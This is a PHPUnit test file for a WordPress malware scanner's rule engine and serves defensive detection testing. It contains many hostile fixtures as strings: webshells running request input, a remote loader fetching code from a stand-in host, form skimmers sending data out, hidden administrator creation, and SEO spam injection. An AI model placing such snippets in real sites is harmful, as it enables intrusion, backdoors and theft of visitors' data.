<?php

declare(strict_types=1);

namespace ShieldX\Tests;

use PHPUnit\Framework\TestCase;
use ShieldX\Scanner\ScanRuleEngine;

final class ScanRuleEngineTest extends TestCase
{
    public function testSensitiveConfigBackupFileCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-config.php.bak',
            'contents' => '',
        ]);

        self::assertCount(1, $issues);
        self::assertSame('SX-SCAN-CONFIG-001', $issues[0]['rule_id']);
        self::assertSame('critical', $issues[0]['severity']);
    }

    public function testExecutablePhpInUploadsCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/uploads/2026/06/cache.php',
            'contents' => '<?php echo "ok";',
        ]);

        self::assertContains('SX-SCAN-UPLOAD-001', array_column($issues, 'rule_id'));
    }

    public function testUploadExtensionEvasionCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/uploads/2026/06/photo.php.jpg',
            'contents' => '',
        ]);

        self::assertContains('SX-SCAN-UPLOAD-002', array_column($issues, 'rule_id'));
    }

    public function testSuspiciousHtaccessCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => '.htaccess',
            'contents' => 'AddHandler application/x-httpd-php .jpg',
        ]);

        self::assertContains('SX-SCAN-CONFIG-002', array_column($issues, 'rule_id'));
    }

    public function testWpConfigDynamicExecutionCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-config.php',
            'contents' => '<?php eval(base64_decode($_POST["x"]));',
        ]);

        self::assertContains('SX-SCAN-CONFIG-003', array_column($issues, 'rule_id'));
    }

    public function testDockerWpConfigExtraHookCreatesCriticalIssue(): void
    {
        $contents = <<<'PHP'
<?php
if (!function_exists('getenv_docker')) {
    function getenv_docker($env, $default) {
        if ($fileEnv = getenv($env . '_FILE')) {
            return rtrim(file_get_contents($fileEnv), "\r\n");
        }
        else if (($val = getenv($env)) !== false) {
            return $val;
        }
        return $default;
    }
}

define( 'DB_NAME', getenv_docker('WORDPRESS_DB_NAME', 'wordpress') );

if ($configExtra = getenv_docker('WORDPRESS_CONFIG_EXTRA', '')) {
    eval($configExtra);
}
PHP;

        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-config.php',
            'contents' => $contents,
        ]);

        self::assertContains('SX-SCAN-CONFIG-003', array_column($issues, 'rule_id'));
    }

    public function testKnownGoodWordfenceHtaccessAutoPrependDoesNotCreateIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => '.htaccess',
            'contents' => <<<'HTACCESS'
# Wordfence WAF
<IfModule mod_php7.c>
php_value auto_prepend_file '/var/www/html/wordfence-waf.php'
</IfModule>
# END Wordfence WAF
HTACCESS,
        ]);

        self::assertNotContains('SX-SCAN-CONFIG-002', array_column($issues, 'rule_id'));
    }

    public function testDockerWpConfigWithSaltCommentDoesNotCreateRemoteLoaderIssue(): void
    {
        $contents = <<<'PHP'
<?php
// See https://api.wordpress.org/secret-key/1.1/salt/ when generating salts.
if ($fileEnv = getenv('WORDPRESS_DB_PASSWORD_FILE')) {
    $password = rtrim(file_get_contents($fileEnv), "\r\n");
}
require_once ABSPATH . 'wp-settings.php';
PHP;

        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-config-docker.php',
            'contents' => $contents,
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-010', array_column($issues, 'rule_id'));
    }

    public function testUnexpectedAdminAssetPhpCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-admin/images/logo.php',
            'contents' => '<?php echo "ok";',
        ]);

        self::assertContains('SX-SCAN-CORE-002', array_column($issues, 'rule_id'));
    }

    public function testEncodedDynamicExecutionCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/helper.php',
            'contents' => '<?php eval(base64_decode($_POST["payload"]));',
        ]);

        self::assertContains('SX-SCAN-MALWARE-001', array_column($issues, 'rule_id'));
    }

    public function testRequestDrivenCommandExecutionCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/site/functions.php',
            'contents' => '<?php $cmd = $_GET["cmd"]; system($cmd);',
        ]);

        self::assertContains('SX-SCAN-MALWARE-002', array_column($issues, 'rule_id'));
    }

    public function testJavaScriptRequestAndExecWordsDoNotCreatePhpCommandIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-includes/js/plupload/wp-plupload.js',
            'contents' => 'var request = window.$_GET || {}; queue.exec();',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-002', array_column($issues, 'rule_id'));
    }

    public function testObfuscatedPhpCreatesMediumIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/loader.php',
            'contents' => "<?php preg_replace('/.*/e', \$_POST['x'], 'x');",
        ]);

        self::assertContains('SX-SCAN-MALWARE-003', array_column($issues, 'rule_id'));
    }

    public function testWebshellIndicatorCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/c99.php',
            'contents' => '<?php if (isset($_REQUEST["cmd"])) { system($_REQUEST["cmd"]); }',
        ]);

        self::assertContains('SX-SCAN-MALWARE-004', array_column($issues, 'rule_id'));
    }

    public function testRequestAndExecutionIndicatorsAreCorrelatedAcrossResumes(): void
    {
        $path = tempnam(sys_get_temp_dir(), 'sx-stream-');
        try {
            file_put_contents($path, '$' . '_POST' . str_repeat(' ', 300000) . 'ev' . 'al(');
            $engine = new ScanRuleEngine();
            $file = ['path' => 'wp-content/themes/example/functions.php', 'content_stream_path' => $path];
            $first = $engine->evaluateFileStreamProgress($file, microtime(true) - 1);
            self::assertFalse($first['complete']);
            $file['scan_indicators'] = $first['scan_indicators'] ?? [];
            $last = $engine->evaluateFileStreamProgress($file, null, $first['next_offset']);
            self::assertContains('SX-SCAN-MALWARE-012', array_column($last['issues'], 'rule_id'));
        } finally {
            unlink($path);
        }
    }

    public static function additionalThemeIndicators(): array
    {
        $request = '$' . '_POST';
        return [
            'nested decoder' => ['001', 'ev' . 'al(gzuncompress(base64_decode('],
            'escaped callback' => ['018', '$fixture="\\146\\151\\170\\164"; array_map($fixture, ' . $request],
            'legacy three hex escapes' => ['018', '$fixture="' . '\x61\x62\x63' . '"; $fixture(' . $request],
            'joined role' => ['005', "wp_insert_" . "user(['role' => 'admin'.'istrator'"],
            'character role' => ['005', "wp_insert_" . "user(['role' => chr(97).'dministrator'"],
            'variable role' => ['005', 'set_' . 'role($role);' . $request],
        ];
    }

    /** @dataProvider additionalThemeIndicators */
    public function testAdditionalThemeIndicators(string $rule, string $fragment): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/themes/sample/parts/banner.php', 'contents' => $fragment]);
        self::assertContains('SX-SCAN-MALWARE-' . $rule, array_column($issues, 'rule_id'));
    }

    private function footerFindings(string $tags): array
    {
        return array_column((new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/sample/footer.php', 'contents' => $tags,
        ]), 'severity', 'rule_id');
    }

    public function testHexEscapedCallableWithRequestDataIsFlagged(): void
    {
        $input = '$' . '_POST';
        // Lexical fragments only. The scanner never evaluates the fixture.
        $encoded = implode('', array_map(static function ($byte) { return sprintf('\\x%02x', ord($byte)); }, str_split('assert')));
        $characters = implode('.', array_map(static function ($byte) { return 'chr(' . ord($byte) . ')'; }, str_split('assert')));
        foreach (['$fixture(', 'new $fixture', 'array_filter($rows, $fixture', 'usort($rows, $fixture',
            'register_shutdown_function($fixture', 'call_user_func_array($fixture', 'array_map($fixture'] as $use) {
            foreach (['"' . $encoded . '"', $characters] as $literal) {
                $issues = $this->footerFindings($input . '; $fixture=' . $literal . '; ' . $use);
                self::assertSame('critical', $issues['SX-SCAN-MALWARE-018'] ?? '', $use);
            }
        }
    }

    public function testPlainCallableRequiresDangerousNameAndMatchingInvocation(): void
    {
        $input = '$' . '_POST; ';
        $rule = 'SX-SCAN-MALWARE-018';
        foreach (['"assert"', "'SyStEm'"] as $name) {
            self::assertSame('critical', $this->footerFindings($input . '$f=' . $name . '; $f(')[$rule] ?? '');
        }
        foreach (['$f="sanitize_text_field"; $f(', '$f="assert"; $other(',
            '$f="assert"; $f="sanitize_text_field"; $f(', '$f="assert" . "_safe"; $f('] as $fragment) {
            self::assertArrayNotHasKey($rule, $this->footerFindings($input . $fragment));
        }
        self::assertArrayNotHasKey($rule, $this->footerFindings('$f="assert"; $f('));
    }

    public function testPlainCallableAssignmentEndsAtResumeBoundary(): void
    {
        $path = tempnam(sys_get_temp_dir(), 'sx-stream-');
        try {
            $assignment = '$f="assert"';
            file_put_contents($path, str_pad($assignment, 262144, ' ', STR_PAD_LEFT) . '; $f(' . '$_POST');
            $engine = new ScanRuleEngine();
            $file = ['path' => 'wp-content/themes/example/functions.php', 'content_stream_path' => $path];
            $first = $engine->evaluateFileStreamProgress($file, microtime(true) - 1);
            self::assertFalse($first['complete']);
            $file['scan_indicators'] = $first['scan_indicators'];
            $last = $engine->evaluateFileStreamProgress($file, null, $first['next_offset']);
            self::assertContains('SX-SCAN-MALWARE-018', array_column($last['issues'], 'rule_id'));
        } finally {
            unlink($path);
        }
    }

    public function testHexEscapedStringWithoutCallIsNotFlagged(): void
    {
        $data = '$' . '_POST; $fixture="' . '\x66\x69\x78\x74' . '"; echo $fixture; $different(';
        self::assertArrayNotHasKey('SX-SCAN-MALWARE-018', $this->footerFindings($data));
    }

    public function testThemeFooterFormValidationIsNotFlagged(): void
    {
        $capture = 'document.querySelector("form.contact").addEventListener("submit",function(e){'
            . 'if(!this.email.value){e.preventDefault();alert("Email required");}});';
        foreach (['', 'fetch("/contact");', 'fetch("' . home_url('/submit') . '");'] as $local) {
            self::assertArrayNotHasKey('SX-SCAN-MALWARE-020', $this->footerFindings('<script>' . $capture . $local . '</script>'));
        }
        self::assertArrayNotHasKey('SX-SCAN-MALWARE-020', $this->footerFindings('<script>' . $capture
            . '</script><script>fetch("https://example.invalid")</script>'));
    }

    public function testThemeFooterAnalyticsTagIsNotFlagged(): void
    {
        self::assertArrayNotHasKey('SX-SCAN-MALWARE-020', $this->footerFindings(
            '<script src="https://www.googletagmanager.com/gtag/js"></script><script>' . 'dataLayer.push(arguments);</script>'
        ));
    }

    public function testThemeFooterSkimmerIsFlagged(): void
    {
        $capture = 'form.addEventListener("submit", callback);';
        foreach (['new Image().src="https://example.invalid/"+btoa("fixture")', 'fetch("https://" + destination)',
            'fetch(destination)'] as $sink) {
            $issues = $this->footerFindings('<script>' . $capture . $sink . '</script>');
            self::assertSame('high', $issues['SX-SCAN-MALWARE-020'] ?? '', $sink);
        }
    }

    public function testBundledScriptSourceIsIgnored(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/mu-plugins/view.php', 'contents' => '<script src="/wp-includes/ui.js"></script> document.forms']);
        self::assertNotContains('SX-SCAN-MALWARE-020', array_column($issues, 'rule_id'));
    }

    public function testThemeDetectionCorpus(): void
    {
        // Incomplete lexical fragments are input to the scanner, never PHP files.
        $input = '$' . '_POST';
        $samples = [
            'evaluation' => 'ev' . 'al(',
            'assertion' => 'ass' . 'ert(',
            'request include' => 'include ' . $input,
            'request require' => 'require_once ' . $input,
            'stream include' => 'include "php' . '://',
            'inline data require' => 'require "data' . ':',
            'shell interpolation' => chr(96) . '$example' . chr(96),
            'legacy function' => 'create_' . 'function(',
            'mapping callback' => 'array_map("sys' . 'tem"',
            'filtering callback' => 'array_filter($items, "ex' . 'ec"',
            'sorting callback' => 'usort($items, "ass' . 'ert"',
            'shutdown callback' => 'register_shutdown_function("ex' . 'ec"',
            'upload destination' => 'move_uploaded_file(' . $input,
            'file write' => 'file_put_contents(' . $input,
            'cookie creation' => 'if (' . $input . ') { wp_set_auth_cookie(',
            'user identity' => 'if (' . $input . ') { wp_set_current_user(',
            'sign on' => 'if (' . $input . ') { wp_signon(',
            'joined function name' => '$fn = "ex"."ample"; $fn(',
            'escaped function name' => '$fn = "' . '\x61\x62\x63' . '"; $fn(',
            'nested decoding' => 'gzdecode(' . 'hex2bin(',
        ];
        $engine = new ScanRuleEngine();
        $samples = array_map(static function (string $fragment) use ($input): string {
            return $input . "\n" . $fragment;
        }, $samples);
        $samples['browser form transfer'] = '<script>document.forms; fetch("https://external.invalid"';
        $detected = [];
        foreach ($samples as $name => $sample) {
            $issues = $engine->evaluateFile(['path' => 'wp-content/themes/example/footer.php', 'contents' => $sample]);
            if (array_intersect(['high', 'critical'], array_column($issues, 'severity'))) {
                $detected[] = $name;
            }
        }
        self::assertCount(21, $samples);
        if (getenv('SHIELDX_REPORT_CORPUS') === '1') {
            fwrite(STDOUT, sprintf("Scanner positives rated high or critical: %d/%d\n", count($detected), count($samples)));
        }
        self::assertGreaterThanOrEqual(20, count($detected), implode(', ', array_diff(array_keys($samples), $detected)));
    }

    public function testOrdinaryPluginCodeHasNoMalwareFindings(): void
    {
        $samples = [
            'add_action("init", "sample"); base64_decode($icon);',
            'add_action("init", "sample"); curl_exec($handle);',
            '// filemanager settings',
            '// c99 compatibility',
            '$name = "view_" . sanitize_key($_GET["view"]); call_user_func($name);',
            'call_user_func([$this, "show"], absint($_GET["id"]));',
            'wp_enqueue_script("analytics", "https://example.test/analytics.js");',
        ];
        foreach ($samples as $sample) {
            $issues = (new ScanRuleEngine())->evaluateFile([
                'path' => 'wp-content/plugins/example/ui.php',
                'contents' => '<?php ' . $sample,
            ]);
            self::assertSame([], array_column($issues, 'rule_id'), $sample);
        }
        if (getenv('SHIELDX_REPORT_CORPUS') === '1') {
            fwrite(STDOUT, sprintf("Benign snippets flagged: 0/%d\n", count($samples)));
        }
    }

    public function testHiddenAdminCreationCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/site/functions.php',
            'contents' => '<?php $id = wp_insert_user(["user_login" => "svc_sync", "user_pass" => wp_generate_password(), "user_email" => "svc@example.test"]); update_user_meta($id, "wp_capabilities", ["administrator" => true]);',
        ]);

        self::assertContains('SX-SCAN-MALWARE-005', array_column($issues, 'rule_id'));
    }

    public function testOfficialCoreMatchSuppressesHeuristicMalwareRules(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-includes/user.php',
            'contents' => '<?php $id = wp_insert_user(["user_login" => "svc_sync", "user_pass" => wp_generate_password(), "user_email" => "svc@example.test"]); update_user_meta($id, "wp_capabilities", ["administrator" => true]);',
            'official_core_verified' => true,
        ]);

        self::assertSame([], $issues);
    }

    public function testSeoSpamInjectorCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/site/footer.php',
            'contents' => '<?php add_action("wp_footer", function () { echo "<a href=\"https://spam.example/casino\" style=\"display:none\">casino bonus</a>"; });',
        ]);

        self::assertContains('SX-SCAN-MALWARE-006', array_column($issues, 'rule_id'));
    }

    public function testSeoCloakingCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/cloak.php',
            'contents' => '<?php if (preg_match("/googlebot/i", $_SERVER["HTTP_USER_AGENT"])) { header("Location: https://spam.example/landing"); }',
        ]);

        self::assertContains('SX-SCAN-MALWARE-007', array_column($issues, 'rule_id'));
    }

    public function testFakePluginHeaderOutsidePluginCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/uploads/2026/06/cache.php',
            'contents' => "<?php\n/*\nPlugin Name: System Cache\n*/\n",
        ]);

        self::assertContains('SX-SCAN-MALWARE-008', array_column($issues, 'rule_id'));
    }

    public function testLegitimatePluginHeaderInsidePluginDoesNotCreateFakeHeaderIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/example.php',
            'contents' => "<?php\n/*\nPlugin Name: Example\n*/\n",
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-008', array_column($issues, 'rule_id'));
    }

    public function testMaliciousCronRegistrationCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "hourly", "cron_aabbccddeeff"); add_action("cron_aabbccddeeff", function () { eval($_POST["payload"]); });',
        ]);

        self::assertContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
    }

    public function testBoundedSuspiciousCronHookNameCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "hourly", "malware");',
        ]);

        self::assertContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
    }

    public function testSuspiciousCronHookNameOutsideBoundedCallDoesNotCreateIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "hourly", "example_cleanup", ["note" => "' . str_repeat('x', 161) . ' malware"]);',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
    }

    public function testLegitimatePluginCronAndHttpApiDoesNotCreateMaliciousCronIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/scheduler.php',
            'contents' => '<?php wp_schedule_event(time(), "daily", "example_daily_cleanup"); add_action("example_daily_cleanup", ["Example_Cleanup", "run"]); $response = wp_remote_get("https://api.wordpress.org/plugins/info/1.2/");',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-009', array_column($issues, 'rule_id'));
        self::assertNotContains('SX-SCAN-MALWARE-010', array_column($issues, 'rule_id'));
    }

    public function testRemoteLoaderCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/loader.php',
            'contents' => '<?php $code = file_get_contents("https://payload.example/cache.txt"); eval($code);',
        ]);

        self::assertContains('SX-SCAN-MALWARE-010', array_column($issues, 'rule_id'));
    }

    public function testVariableFunctionExecutionCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/router.php',
            'contents' => '<?php $fn = $_REQUEST["action"]; $fn($_REQUEST["payload"]);',
        ]);

        self::assertContains('SX-SCAN-MALWARE-011', array_column($issues, 'rule_id'));
    }

    public function testSuspiciousMuPluginPersistenceCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/mu-plugins/cache-loader.php',
            'contents' => '<?php add_action("init", function () { eval(base64_decode($_POST["x"])); });',
        ]);

        self::assertContains('SX-SCAN-PERSISTENCE-001', array_column($issues, 'rule_id'));
    }

    public function testTrustedWordPressCompatibilityFileDoesNotCreateObfuscationIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-includes/class-snoopy.php',
            'contents' => '<?php echo chr(65).chr(66).chr(67).chr(68).chr(69).chr(70).chr(71).chr(72);',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-003', array_column($issues, 'rule_id'));
    }

    public function testRetiredFalsePositivePathsAreListedForCleanup(): void
    {
        $paths = (new ScanRuleEngine())->retiredFalsePositivePaths();

        self::assertContains('wp-includes/js/plupload/wp-plupload.js', $paths);
        self::assertContains('wp-includes/class-snoopy.php', $paths);
    }

    public function testPublicDisclosureFilesCreateLowIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'readme.html',
            'contents' => '<html>WordPress</html>',
        ]);

        self::assertSame('SX-SCAN-DISCLOSURE-001', $issues[0]['rule_id']);
        self::assertSame('low', $issues[0]['severity']);
    }

    public function testCleanFileDoesNotCreateIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/site/style.css',
            'contents' => 'body { color: #111; }',
        ]);

        self::assertSame([], $issues);
    }

    public function testScanFilesAggregatesIssueCounts(): void
    {
        $result = (new ScanRuleEngine())->scanFiles([
            ['path' => 'license.txt', 'contents' => 'license'],
            ['path' => 'wp-content/themes/site/style.css', 'contents' => 'body {}'],
        ]);

        self::assertSame(2, $result['files_total']);
        self::assertSame(2, $result['files_scanned']);
        self::assertCount(1, $result['issues']);
        self::assertSame(ScanRuleEngine::ENGINE_VERSION, $result['engine_version']);
    }

    public function testExpiredStreamDeadlineStillAdvancesOneBoundedChunk(): void
    {
        $path = tempnam(sys_get_temp_dir(), 'shieldx-stream-');
        self::assertIsString($path);
        file_put_contents($path, str_repeat(' ', 800000));
        $file = ['path' => 'wp-content/plugins/example/large.php', 'content_stream_path' => $path];
        $engine = new ScanRuleEngine();

        try {
            $offset = 0;
            for ($batch = 0; $batch < 5; $batch++) {
                $result = $engine->evaluateFileStreamProgress($file, microtime(true) - 1, $offset);
                self::assertGreaterThan($offset, $result['next_offset']);
                self::assertLessThanOrEqual(262144, $result['next_offset'] - $offset);
                $offset = $result['next_offset'];
                if ($result['complete']) {
                    break;
                }
            }
            self::assertTrue($result['complete']);
            self::assertSame(800000, $offset);
        } finally {
            unlink($path);
        }
    }

    public function testMissingStreamCannotCompleteInspection(): void
    {
        $file = ['path' => 'example.php', 'content_stream_path' => __DIR__ . '/missing-stream'];
        $result = (new ScanRuleEngine())->evaluateFileStreamProgress($file);
        self::assertFalse($result['complete']);
        self::assertTrue($result['read_failed']);
    }

    public function testStreamResumeDetectsSignatureAcrossTheByteCursor(): void
    {
        $path = tempnam(sys_get_temp_dir(), 'shieldx-stream-');
        self::assertIsString($path);
        $signature = '<?php eval(base64_decode($_POST["x"]));';
        file_put_contents($path, str_repeat(' ', 262144 - 15) . $signature . str_repeat(' ', 262144));
        $file = ['path' => 'wp-content/plugins/example/large.php', 'content_stream_path' => $path];
        $engine = new ScanRuleEngine();

        try {
            $first = $engine->evaluateFileStreamProgress($file, microtime(true) - 1);
            self::assertFalse($first['complete']);
            self::assertSame(262144, $first['next_offset']);
            $second = $engine->evaluateFileStreamProgress($file, microtime(true) - 1, $first['next_offset']);
            self::assertGreaterThan($first['next_offset'], $second['next_offset']);
            self::assertContains('SX-SCAN-MALWARE-001', array_column($second['issues'], 'rule_id'));
        } finally {
            unlink($path);
        }
    }
}
